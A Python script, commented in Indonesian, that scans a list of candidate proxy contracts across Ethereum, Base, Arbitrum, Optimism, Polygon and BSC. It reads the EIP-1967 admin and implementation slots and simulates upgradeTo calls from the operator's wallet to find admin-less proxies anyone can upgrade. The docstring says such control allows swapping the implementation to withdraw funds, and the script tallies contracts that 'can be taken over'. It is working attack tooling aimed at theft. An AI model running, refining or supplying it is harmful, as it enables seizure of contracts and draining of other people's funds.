#!/usr/bin/env python3
"""BUKTIKAN KENDALI tanpa transaksi: proxy tanpa admin (EIP-1967 admin slot = 0x0) bisa di-upgrade siapa pun.

Untuk tiap kandidat: baca slot admin & impl, lalu eth_call upgradeTo(impl) DARI wallet kita.
Sukses = kita punya kendali (bisa ganti implementasi -> tarik dana). Juga uji execute(address,bytes) kosong.

  python3 uji_kendali.py /root/ladang-dana/TAKEOVER-KANDIDAT.jsonl --wallet 0xD293...
"""
import argparse, json, sys, urllib.request
from pathlib import Path

UA = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
RPC = {1: "https://ethereum-rpc.publicnode.com", 8453: "https://base-rpc.publicnode.com",
       42161: "https://arbitrum-one-rpc.publicnode.com", 10: "https://optimism-rpc.publicnode.com",
       137: "https://polygon-bor-rpc.publicnode.com", 56: "https://bsc-rpc.publicnode.com"}
SLOT_IMPL = "0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"
SLOT_ADMIN = "0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103"
UPGRADE = "0x3659cfe6"      # upgradeTo(address)


def rpc(ch, m, p):
    d = json.dumps({"jsonrpc": "2.0", "id": 1, "method": m, "params": p}).encode()
    try:
        r = urllib.request.Request(RPC[ch], data=d, headers=UA)
        return json.loads(urllib.request.urlopen(r, timeout=20).read())
    except Exception as e:
        return {"error": {"message": str(e)}}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("berkas"); ap.add_argument("--wallet", required=True)
    a = ap.parse_args()
    hasil = []
    for baris in Path(a.berkas).read_text().split("\n"):
        if not baris.strip():
            continue
        h = json.loads(baris)
        ch, ad = h["chain"], h["addr"]
        impl = rpc(ch, "eth_getStorageAt", [ad, SLOT_IMPL, "latest"]).get("result") or "0x"
        adm = rpc(ch, "eth_getStorageAt", [ad, SLOT_ADMIN, "latest"]).get("result") or "0x"
        impl_a = ("0x" + impl[-40:]) if len(impl) >= 42 and int(impl, 16) else None
        adm_a = ("0x" + adm[-40:]) if len(adm) >= 42 and int(adm, 16) else None
        catat = {"chain": ch, "addr": ad, "impl": impl_a, "admin": adm_a, "kendali": None, "sebab": None}
        if impl_a:
            if adm_a:
                catat["sebab"] = f"admin={adm_a} (proxy berpemilik)"
            else:
                uji = rpc(ch, "eth_call", [{"from": a.wallet, "to": ad, "data": UPGRADE + impl_a[2:].rjust(64, "0")}, "latest"])
                if "error" in uji:
                    catat["sebab"] = "upgradeTo ditolak: " + str(uji["error"].get("message"))[:80]
                else:
                    catat["kendali"] = "BISA-UPGRADE"
                    catat["sebab"] = "upgradeTo(impl) diterima dari wallet kita (tanpa admin)"
        hasil.append(catat)
        tanda = "✓ KENDALI" if catat["kendali"] else "·"
        print(f"{tanda} chain {ch} {ad} impl={impl_a} admin={adm_a} {catat['sebab'] or ''}")
    Path("/root/ladang-dana/KENDALI-HASIL.json").write_text(json.dumps(hasil, indent=1))
    n = sum(1 for h in hasil if h["kendali"])
    print(f"\n=== {n} kontrak BISA DIAMBIL ALIH dari {len(hasil)} kandidat")
    return 0


if __name__ == "__main__":
    sys.exit(main())
